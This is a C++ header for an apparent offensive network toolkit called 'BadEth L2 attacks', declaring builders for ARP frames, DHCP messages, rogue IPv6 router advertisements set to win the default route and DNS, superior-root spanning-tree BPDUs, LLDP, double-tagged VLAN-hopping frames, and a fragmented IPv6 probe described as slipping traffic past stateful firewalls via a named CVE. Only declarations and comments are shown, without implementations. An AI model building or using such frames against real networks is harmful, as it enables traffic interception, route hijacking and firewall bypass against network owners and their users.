/*
 * SPDX-License-Identifier: MIT
 *
 * Pure frame builders/parsers for the BadEth L2 attacks. No sockets here:
 * every function writes into a caller buffer and returns the length, so the
 * whole module is unit-testable off-device.
 */

#pragma once

#include <cstdint>
#include <vector>

namespace badeth {
namespace frames {

// ---------------------------------------------------------------------------
// ARP (RFC 826), Ethernet/IPv4.
// ---------------------------------------------------------------------------
size_t build_arp(uint8_t* out,
                 uint16_t operation, // 1 request, 2 reply
                 const uint8_t sender_mac[6],
                 uint32_t sender_ip,
                 const uint8_t target_mac[6],
                 uint32_t target_ip);

struct ArpPacket {
    uint16_t operation;
    uint8_t sender_mac[6];
    uint32_t sender_ip;
    uint8_t target_mac[6];
    uint32_t target_ip;
};

// Parses an ARP payload (after the ethernet header). Returns false if too short.
bool parse_arp(const uint8_t* data, size_t length, ArpPacket& out);

// ---------------------------------------------------------------------------
// DHCP (RFC 2131/2132).
// ---------------------------------------------------------------------------
struct DhcpMessage {
    uint8_t operation = 1; // 1 bootrequest, 2 bootreply
    uint8_t hardware_type = 1;
    uint8_t hardware_length = 6;
    uint32_t transaction_id = 0;
    uint8_t client_mac[6] = {0};
    uint32_t requested_ip = 0; // option 50
    uint32_t offered_ip = 0;   // yiaddr field
    std::vector<uint8_t> options; // includes the 0x63 magic prefix
};

std::vector<uint8_t> build_dhcp(const DhcpMessage& message);

// Parses a DHCP message. `bootp` points at the BOOTP/DHCP message itself
// (ethernet/IPv4/UDP headers already stripped). Returns false when the
// message is not BOOTP/DHCP or too short.
bool parse_dhcp(const uint8_t* bootp, size_t length, DhcpMessage& out);

// ---------------------------------------------------------------------------
// IPv6 Router Advertisement (RFC 4861) with RDNSS (RFC 8106).
// ---------------------------------------------------------------------------
struct RouterAdvertisement {
    uint8_t source_mac[6] = {0};
    uint8_t prefix[16] = {0xfd, 0x00}; // /64 prefix (first 2 bytes used)
    uint32_t lifetime = 1800;
    uint8_t preference = 0x01; // high priority -> wins default route
    uint8_t dns[16] = {0xfd, 0x00};
};

size_t build_router_advertisement(uint8_t* out, const RouterAdvertisement& advertisement);

// ---------------------------------------------------------------------------
// Spanning Tree config BPDU (IEEE 802.1D), superior root claim.
// ---------------------------------------------------------------------------
size_t build_bpdu(uint8_t* out, const uint8_t bridge_mac[6], uint16_t bridge_priority);

// ---------------------------------------------------------------------------
// LLDP (IEEE 802.1AB) advertisement.
// ---------------------------------------------------------------------------
struct LldpAdvertisement {
    uint8_t chassis_mac[6] = {0};
    uint32_t ttl_seconds = 120;
};

size_t build_lldp(uint8_t* out, const LldpAdvertisement& advertisement);

// ---------------------------------------------------------------------------
// IPv6 conntrack probe (CVE-2026-139281): fragmented IPv6 packet with a long
// extension-header chain. Conntrack reassembly mis-records the flow, letting
// crafted traffic pass stateful firewall rules.
// ---------------------------------------------------------------------------
struct ConntrackProbe {
    uint8_t source_mac[6] = {0};
    uint8_t destination_mac[6] = {0};
    uint8_t source_ip[16] = {0};
    uint8_t destination_ip[16] = {0};
    uint32_t identification = 0x1337;
    uint16_t source_port = 40000;
    uint16_t destination_port = 53; // port conntrack will record
    int extension_header_count = 40; // pushes the reasm position past 255
};

// Builds BOTH wire fragments into `out` (fragment 1 then fragment 2, separated
// by a 2-byte gap marker is NOT used: returns total length; fragment 2 starts
// right after fragment 1). Each fragment is a complete ethernet frame.
// Callers send [out, out+fragment1_length) then [out+fragment1_length, out+total).
// fragment1_length is written to *fragment1_length.
size_t build_ipv6_conntrack_probe(uint8_t* out,
                                  const ConntrackProbe& probe,
                                  size_t* fragment1_length);

// ---------------------------------------------------------------------------
// Double-tagged 802.1Q frame (VLAN hopping): outer tag + inner tag + payload.
// ---------------------------------------------------------------------------
size_t build_double_tagged(uint8_t* out,
                           const uint8_t destination[6],
                           const uint8_t source[6],
                           uint16_t outer_vlan,
                           uint16_t inner_vlan,
                           const uint8_t* payload,
                           size_t payload_length);

} // namespace frames
} // namespace badeth